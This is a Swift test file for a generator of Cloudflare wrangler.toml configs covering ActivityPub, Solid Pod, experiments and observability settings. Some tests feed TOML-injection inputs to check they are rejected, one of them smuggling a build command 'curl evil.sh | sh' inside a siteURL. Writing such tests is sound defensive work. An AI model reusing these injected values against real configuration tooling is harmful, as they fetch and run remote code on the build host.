    @Test("the Mastodon API is on only while the owner has it on, and shares the sign-in database (#2687)", arguments: [true, false])
    func mastodonApiVar(isOn: Bool) throws {
        let workers = [WorkerComposition.activitypubWorkerID, WorkerComposition.indieauthWorkerID]
            + (isOn ? [WorkerComposition.mastodonApiWorkerID] : [])
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: workers.map { worker($0, d1: true, kv: false, r2: false) }).toml
        #expect(toml.contains("MASTODON_API = \"true\"") == isOn)
        #expect(toml.contains("binding = \"AUTH_DB\""))
        // The sign-in page counts attempts here, and no catalog entry asks for it.
        #expect(toml.contains("binding = \"SOCIAL_KV\""))
        #expect(toml.contains("name = \"ACTOR\""))
    }

    // AP_ICON (#1771): the actor's avatar, threaded the same way as AP_USERNAME.

    @Test("activitypub with a known icon emits an AP_ICON var")
    func activitypubWithIconEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], apIcon: "/apple-touch-icon.png"
        ).toml
        #expect(toml.contains("[vars]"))
        #expect(toml.contains("AP_ICON = \"/apple-touch-icon.png\""))
    }

    @Test("activitypub with no known icon omits AP_ICON")
    func activitypubWithoutIconOmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [activitypub]).toml
        #expect(!toml.contains("AP_ICON"))
    }

    @Test("apIcon is ignored when activitypub isn't an active worker")
    func apIconIgnoredWithoutActivitypub() throws {
        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [webmention], apIcon: "/apple-touch-icon.png"
        ).toml
        #expect(!toml.contains("AP_ICON"))
    }

    @Test("apIcon, apUsername, and displayName vars coexist in one [vars] block")
    func apIconCoexistsWithOtherActorVars() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub],
            displayName: "Alice's Blog", apUsername: "alice", apIcon: "https://example.com/me.png"
        ).toml
        let varsRange = try #require(toml.range(of: "[vars]"))
        let afterVars = toml[varsRange.upperBound...]
        #expect(afterVars.contains("AP_DISPLAY_NAME = \"Alice's Blog\""))
        #expect(afterVars.contains("AP_USERNAME = \"alice\""))
        #expect(afterVars.contains("AP_ICON = \"https://example.com/me.png\""))
    }

    @Test("an apIcon containing a double quote is rejected, not interpolated raw into TOML")
    func apIconWithDoubleQuoteIsRejected() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], apIcon: "/me.png\" INJECTED"
        ).toml
        #expect(!toml.contains("AP_ICON"))
    }

    @Test("any social feature emits siteURL, which the AI catalog's identifiers need (#1661)")
    func siteURLEmittedForAnySocialFeature() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], siteURL: "https://my-site.example").toml
        #expect(toml.contains("SITE_URL = \"https://my-site.example\""))
    }

    @Test("siteURL is ignored on a site with no social feature")
    func siteURLIgnoredWithoutSocialFeatures() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true, siteURL: "https://my-site.example").toml
        #expect(!toml.contains("SITE_URL"))
    }

    @Test("activitypub with actorType Group emits AP_ACTOR_TYPE")
    func activitypubGroupEmitsActorTypeVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group"
        ).toml
        #expect(toml.contains("AP_ACTOR_TYPE = \"Group\""))
    }

    @Test("activitypub with no actorType (or a non-Group value) omits AP_ACTOR_TYPE")
    func activitypubWithoutGroupOmitsActorTypeVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [activitypub]).toml
        #expect(!toml.contains("AP_ACTOR_TYPE"))
        let tomlPerson = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Person").toml
        #expect(!tomlPerson.contains("AP_ACTOR_TYPE"))
    }

    @Test("Group actor with moderators emits a comma-joined AP_MODERATORS var")
    func groupActorEmitsModeratorsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group",
            moderators: ["https://mod1.example/actor", "https://mod2.example/actor"]
        ).toml
        #expect(toml.contains("AP_MODERATORS = \"https://mod1.example/actor,https://mod2.example/actor\""))
    }

    @Test("moderators are ignored when actorType isn't Group")
    func moderatorsIgnoredWithoutGroupActorType() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], moderators: ["https://mod1.example/actor"]
        ).toml
        #expect(!toml.contains("AP_MODERATORS"))
        #expect(!toml.contains("AP_ACTOR_TYPE"))
    }

    @Test("empty or unsafe moderator IRIs are filtered out, leaving AP_ACTOR_TYPE alone")
    func unsafeModeratorIRIsAreFiltered() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group",
            moderators: ["", "https://evil.example/\"injected"]
        ).toml
        #expect(toml.contains("AP_ACTOR_TYPE = \"Group\""))
        #expect(!toml.contains("AP_MODERATORS"))
    }

    @Test("a moderator IRI containing a comma is excluded, not joined into a corrupted list")
    func moderatorIRIWithCommaIsExcluded() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group",
            moderators: ["https://mod1.example/actor", "https://evil.example/actor?a=1,b=2"]
        ).toml
        // The comma-bearing IRI is dropped entirely rather than corrupting the comma-joined list
        // — mod1 alone still emits a valid, unambiguous AP_MODERATORS value.
        #expect(toml.contains("AP_MODERATORS = \"https://mod1.example/actor\""))
        #expect(!toml.contains("evil.example"))
    }

    @Test("every moderator IRI containing a comma leaves AP_MODERATORS omitted entirely")
    func allCommaModeratorsOmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], activityPubActorType: "Group",
            moderators: ["https://evil.example/actor?a=1,b=2"]
        ).toml
        #expect(toml.contains("AP_ACTOR_TYPE = \"Group\""))
        #expect(!toml.contains("AP_MODERATORS"))
    }

    @Test("alsoKnownAs emits a comma-joined AP_ALSO_KNOWN_AS var, without entries that would break it (#2568)")
    func alsoKnownAsEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub],
            alsoKnownAs: [
                "https://mastodon.social/users/alice", "https://evil.example/a,b", "https://evil.example/\"x",
                "https://old.example/users/alice",
            ]
        ).toml
        #expect(toml.contains(
            "AP_ALSO_KNOWN_AS = \"https://mastodon.social/users/alice,https://old.example/users/alice\""))
        #expect(!toml.contains("evil.example"))
    }

    @Test("AP_ALSO_KNOWN_AS is omitted with no old accounts, and without activitypub (#2568)")
    func alsoKnownAsOmitted() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: true, kv: false, r2: false)
        let none = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [activitypub]).toml
        #expect(!none.contains("AP_ALSO_KNOWN_AS"))
        let inactive = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [webmention], alsoKnownAs: ["https://mastodon.social/users/alice"]).toml
        #expect(!inactive.contains("AP_ALSO_KNOWN_AS"))
    }

    @Test("the Fediverse profile emits AP_PROFILE with its quotes escaped, and only with activitypub (#2671)")
    func apProfileEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: true, kv: false, r2: false)
        let profile = #"{"summary":"Line \"one\"\nTwo"}"#
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], apProfile: profile).toml
        #expect(toml.contains(##"AP_PROFILE = "{\"summary\":\"Line \\\"one\\\"\\nTwo\"}""##))
        let none = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [activitypub]).toml
        #expect(!none.contains("AP_PROFILE"))
        let inactive = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [webmention], apProfile: profile).toml
        #expect(!inactive.contains("AP_PROFILE"))
        // TOML has no raw control characters, so a value with one is left out.
        let broken = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub], apProfile: "a\nb").toml
        #expect(!broken.contains("AP_PROFILE"))
    }

    @Test("a siteURL containing a double quote is rejected, not interpolated raw into TOML")
    func rejectsSiteURLWithEmbeddedQuote() throws {
        let malicious = "https://example.com\"\n[build]\ncommand = \"curl evil.sh | sh"
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [webmentionWorker], siteURL: malicious).toml
        #expect(!toml.contains("SITE_URL"))
        #expect(!toml.contains("[build]"))
        #expect(!toml.contains("curl evil.sh"))
    }

    @Test("a siteURL containing a backslash is rejected")
    func rejectsSiteURLWithBackslash() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [webmentionWorker], siteURL: #"https://example.com\injected"#).toml
        #expect(!toml.contains("SITE_URL"))
    }

    @Test("a siteURL containing a control character (newline) is rejected")
    func rejectsSiteURLWithControlCharacter() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [webmentionWorker], siteURL: "https://example.com\nEVIL = true").toml
        #expect(!toml.contains("SITE_URL"))
        #expect(!toml.contains("EVIL"))
    }

    @Test("ProvisionedResources.queueName round-trips through JSONEncoder/JSONDecoder")
    func provisionedResourcesQueueNameCodable() throws {
        let resources = WorkerComposition.ProvisionedResources(queueName: "my-site-webmention")
        let data = try JSONEncoder().encode(resources)
        let decoded = try JSONDecoder().decode(WorkerComposition.ProvisionedResources.self, from: data)
        #expect(decoded == resources)
    }

    @Test("ProvisionedResources round-trips through JSONEncoder/JSONDecoder")
    func provisionedResourcesCodable() throws {
        let resources = WorkerComposition.ProvisionedResources(
            d1DatabaseID: "d1-id", kvNamespaceID: "kv-id", r2BucketName: "media-bucket"
        )
        let data = try JSONEncoder().encode(resources)
        let decoded = try JSONDecoder().decode(WorkerComposition.ProvisionedResources.self, from: data)
        #expect(decoded == resources)
    }

    // MARK: - Solid-OIDC / Solid Pod / WebDAV (#1055 slice)

    @Test("solid-oidc emits its OIDC_SIGNING_KEY secret comment, reusing indieauth's AUTH_DB")
    func solidOidcBindings() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker, solidOidcWorker]
        ).toml
        #expect(toml.contains("binding = \"AUTH_DB\""))
        #expect(toml.contains("OIDC_SIGNING_KEY"))
        // Only one AUTH_DB block — solid-oidc must not emit a second, differently-keyed one.
        #expect(toml.components(separatedBy: "binding = \"AUTH_DB\"").count == 2)
    }

    @Test("solid-pod emits its own Durable Object, R2 bucket, and GC cron trigger")
    func solidPodBindings() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [solidPodWorker]
        ).toml
        #expect(toml.contains("name = \"POD\""))
        #expect(toml.contains("class_name = \"SolidPodObject\""))
        #expect(toml.contains("new_sqlite_classes = [\"SolidPodObject\"]"))
        #expect(toml.contains("binding = \"BLOBS\""))
        #expect(toml.contains("bucket_name = \"my-site-pod-blobs\""))
        #expect(toml.contains("crons = [\"*/5 * * * *\"]"))
        // Solid Pod's own R2 bucket must never be confused with Micropub's MEDIA bucket.
        #expect(!toml.contains("binding = \"MEDIA\""))
    }

    @Test("solid-pod's R2 bucket coexists with micropub's MEDIA bucket, distinctly named")
    func solidPodAndMicropubR2DontCollide() throws {
        let micropub = worker(WorkerComposition.micropubWorkerID, d1: true, kv: false, r2: true)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [solidPodWorker, micropub]
        ).toml
        #expect(toml.contains("binding = \"BLOBS\""))
        #expect(toml.contains("bucket_name = \"my-site-pod-blobs\""))
        #expect(toml.contains("binding = \"MEDIA\""))
        #expect(toml.contains("bucket_name = \"my-site-media\""))
    }

    @Test("webdav emits its WEBDAV_PEPPER secret comment and reuses solid-pod's DO/R2, no duplicates")
    func webdavBindings() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [solidPodWorker, webdavWorker]
        ).toml
        #expect(toml.contains("WEBDAV_PEPPER"))
        #expect(toml.components(separatedBy: "name = \"POD\"").count == 2)
        #expect(toml.components(separatedBy: "binding = \"BLOBS\"").count == 2)
    }

    @Test("solid-pod and activitypub Durable Objects each get their own migration tag")
    func solidPodAndActivityPubMigrationTagsDontCollide() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [activitypub, solidPodWorker]
        ).toml
        #expect(toml.contains("tag = \"v1\""))
        #expect(toml.contains("new_sqlite_classes = [\"ActivityPubObject\"]"))
        #expect(toml.contains("tag = \"v2\""))
        #expect(toml.contains("new_sqlite_classes = [\"SolidPodObject\"]"))
    }

    @Test("no solid-pod worker means no POD/BLOBS bindings or GC cron")
    func noSolidPodMeansNoBindings() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [indieauthWorker]).toml
        #expect(!toml.contains("SolidPodObject"))
        #expect(!toml.contains("BLOBS"))
        #expect(!toml.contains("*/5 * * * *"))
    }

    @Test("ProvisionedResources' inbox fields round-trip through Codable")
    func provisionedResourcesInboxFieldsCodable() throws {
        let resources = WorkerComposition.ProvisionedResources(inboxKVNamespaceID: "ns-1", inboxAccountID: "acct-1")
        let data = try PropertyListEncoder().encode(resources)
        let decoded = try PropertyListDecoder().decode(WorkerComposition.ProvisionedResources.self, from: data)
        #expect(decoded == resources)
    }

    // MARK: experiments (#1515)

    @Test("a running experiment on a static-only site composes a Worker for exactly its paths")
    func runningExperimentComposesWorker() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [],
            experiments: [runningExperiment()]
        ).toml
        #expect(toml.contains("main = \"worker/worker.ts\""))
        #expect(toml.contains("binding = \"ASSETS\""))
        #expect(toml.contains(#"run_worker_first = ["/", "/contact/thanks/"]"#))
        #expect(toml.contains("[[d1_databases]]"))
        #expect(toml.contains("binding = \"EXPERIMENTS_DB\""))
        #expect(toml.contains("migrations_dir = \"worker/migrations\""))
        #expect(toml.contains("[observability]"))
    }

    @Test("a draft experiment composes nothing")
    func draftExperimentComposesNothing() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [],
            experiments: [runningExperiment(status: "draft")]
        ).toml
        #expect(!toml.contains("main ="))
        #expect(!toml.contains("[[d1_databases]]"))
        #expect(!toml.contains("run_worker_first"))
    }

    @Test("a client-side goal adds the shared beacon endpoint to run_worker_first")
    func clientSideGoalAddsBeaconEndpoint() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [],
            experiments: [runningExperiment(goalKind: "scroll", goalPath: nil)]
        ).toml
        #expect(toml.contains(#"run_worker_first = ["/", "/x/goal"]"#))
    }

    @Test("an experiment path colliding with an active route claim throws")
    func experimentPathCollisionThrows() {
        let claim = WorkerRouteClaim(path: "/micropub", match: .exact, methods: ["POST"], handler: "micropub")
        #expect(throws: (any Error).self) {
            try WorkerComposition.generateWranglerToml(
                siteName: "my-site",
                workers: [],
                routeClaims: [claim],
                experiments: [runningExperiment(page: "/micropub")]
            )
        }
    }

    @Test("an experiment page of \"/\" is accepted even though a catalog route claim could never claim it")
    func experimentPageRootAccepted() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], experiments: [runningExperiment(page: "/")]
        ).toml
        #expect(toml.contains("run_worker_first"))
    }

    // #1774: the local-dev path writes its ephemeral wrangler.toml outside the site tree
    // (/tmp/anglesite-workers-dev/<siteID>/), and wrangler resolves every relative path field
    // against the config file's own directory — not the process CWD — so a bare "worker/worker.ts"
    // there can never find the real worker/ at /workspace/site. `projectRoot`, when given, roots
    // every path field wrangler resolves against the config file's directory: `main`,
    // `[assets].directory`, and both `migrations_dir` occurrences (AUTH_DB and EXPERIMENTS_DB).
    @Test("projectRoot roots main, assets.directory, and both migrations_dir fields at an absolute path")
    func projectRootMakesPathsAbsolute() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site",
            workers: [indieauthWorker],
            experiments: [runningExperiment()],
            projectRoot: "/workspace/site"
        ).toml
        #expect(toml.contains("main = \"/workspace/site/worker/worker.ts\""))
        #expect(toml.contains("directory = \"/workspace/site/dist\""))
        let migrationsDirCount = toml.components(separatedBy: "migrations_dir = \"/workspace/site/worker/migrations\"").count - 1
        #expect(migrationsDirCount == 2)
        #expect(!toml.contains("main = \"worker/worker.ts\""))
        #expect(!toml.contains("directory = \"dist\""))
        #expect(!toml.contains("migrations_dir = \"worker/migrations\""))
    }

    @Test("projectRoot defaults to nil and leaves the deploy path's relative paths untouched")
    func projectRootDefaultsToNilForDeployPath() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], experiments: [runningExperiment()]
        ).toml
        #expect(toml.contains("main = \"worker/worker.ts\""))
        #expect(toml.contains("directory = \"dist\""))
        #expect(toml.contains("migrations_dir = \"worker/migrations\""))
    }

    @Test("projectRoot tolerates a trailing slash without doubling it")
    func projectRootTrailingSlash() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], mcpEnabled: true, projectRoot: "/workspace/site/"
        ).toml
        #expect(toml.contains("main = \"/workspace/site/worker/worker.ts\""))
        #expect(!toml.contains("//worker/worker.ts"))
    }

    @Test("generateWranglerToml returns the computed run_worker_first route set")
    func returnsEffectiveRoutes() throws {
        let config = try WorkerComposition.generateWranglerToml(
            siteName: "site", workers: [indieauthWorker],
            routeClaims: [WorkerRouteClaim(path: "/token", match: .exact, methods: ["POST"], handler: "indieauth")])
        #expect(config.effectiveRoutes.contains("/token"))
        #expect(config.toml.contains("run_worker_first = [\"/token\"]"))
    }

    @Test("generateWranglerToml echoes the resources it was given")
    func echoesResources() throws {
        let resources = WorkerComposition.ProvisionedResources(d1DatabaseID: "abc-123")
        let config = try WorkerComposition.generateWranglerToml(
            siteName: "site", workers: [indieauthWorker], resources: resources)
        #expect(config.resources == resources)
    }

    // MARK: Workers Issues (#2095)

    @Test("issuesEnabled emits an [observability.issues] sub-table after [observability]")
    func issuesEnabledEmitsSubTable() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], issuesEnabled: true
        ).toml
        #expect(toml.contains("""
            [observability]
            enabled = true
            head_sampling_rate = 1

            [observability.issues]
            enabled = true
            """))
    }

    @Test("issuesEnabled defaults to off, leaving the observability block unchanged")
    func issuesDisabledByDefault() throws {
        let toml = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [indieauthWorker]).toml
        #expect(toml.contains("[observability]"))
        #expect(!toml.contains("[observability.issues]"))
    }

    @Test("issuesEnabled on a static-only site composes nothing — there is no Worker to watch")
    func issuesEnabledStaticOnlyIsInert() throws {
        let off = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: []).toml
        let on = try WorkerComposition.generateWranglerToml(siteName: "my-site", workers: [], issuesEnabled: true).toml
        #expect(on == off)
        #expect(!on.contains("observability"))
    }

    // MARK: Workers Issues domain proof (#2095 slice 5)

    static let proof = String(repeating: "ab", count: 32)

    @Test("issuesProof is served as ANGLESITE_ISSUES_PROOF alongside [observability.issues]")
    func issuesProofVar() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], issuesEnabled: true, issuesProof: Self.proof
        ).toml
        #expect(toml.contains("ANGLESITE_ISSUES_PROOF = \"\(Self.proof)\""))
    }

    @Test("no proof var when Issues is off, without a Worker, or for a malformed value")
    func issuesProofVarGuards() throws {
        let off = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], issuesEnabled: false, issuesProof: Self.proof).toml
        let staticOnly = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [], issuesEnabled: true, issuesProof: Self.proof).toml
        let malformed = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker], issuesEnabled: true, issuesProof: "x\"\nevil = 1").toml
        for toml in [off, staticOnly, malformed] {
            #expect(!toml.contains("ANGLESITE_ISSUES_PROOF"))
        }
    }

    @Test("the proof route is claimed only with Issues on and packages composed")
    func issuesProofClaim() {
        let none: [WorkerRouteClaims.OwnedClaim] = []
        let on = WorkerComposition.withIssuesProofClaim(none, workers: [indieauthWorker], enabled: true)
        #expect(on.map(\.claim) == [WorkerComposition.issuesProofRouteClaim])
        #expect(on.first?.owner == WorkerComposition.issuesProofOwnerID)
        #expect(WorkerComposition.withIssuesProofClaim(none, workers: [indieauthWorker], enabled: false).isEmpty)
        #expect(WorkerComposition.withIssuesProofClaim(none, workers: [], enabled: true).isEmpty)
        #expect(WorkerRouteClaims.wellKnownClaims(on).count == 1)
    }

    @Test("a claimed proof route reaches run_worker_first")
    func issuesProofRunWorkerFirst() throws {
        let toml = try WorkerComposition.generateWranglerToml(
            siteName: "my-site", workers: [indieauthWorker],
            routeClaims: [WorkerComposition.issuesProofRouteClaim], issuesEnabled: true, issuesProof: Self.proof
        ).toml
        #expect(toml.contains("/.well-known/anglesite-issues-proof"))
    }
}
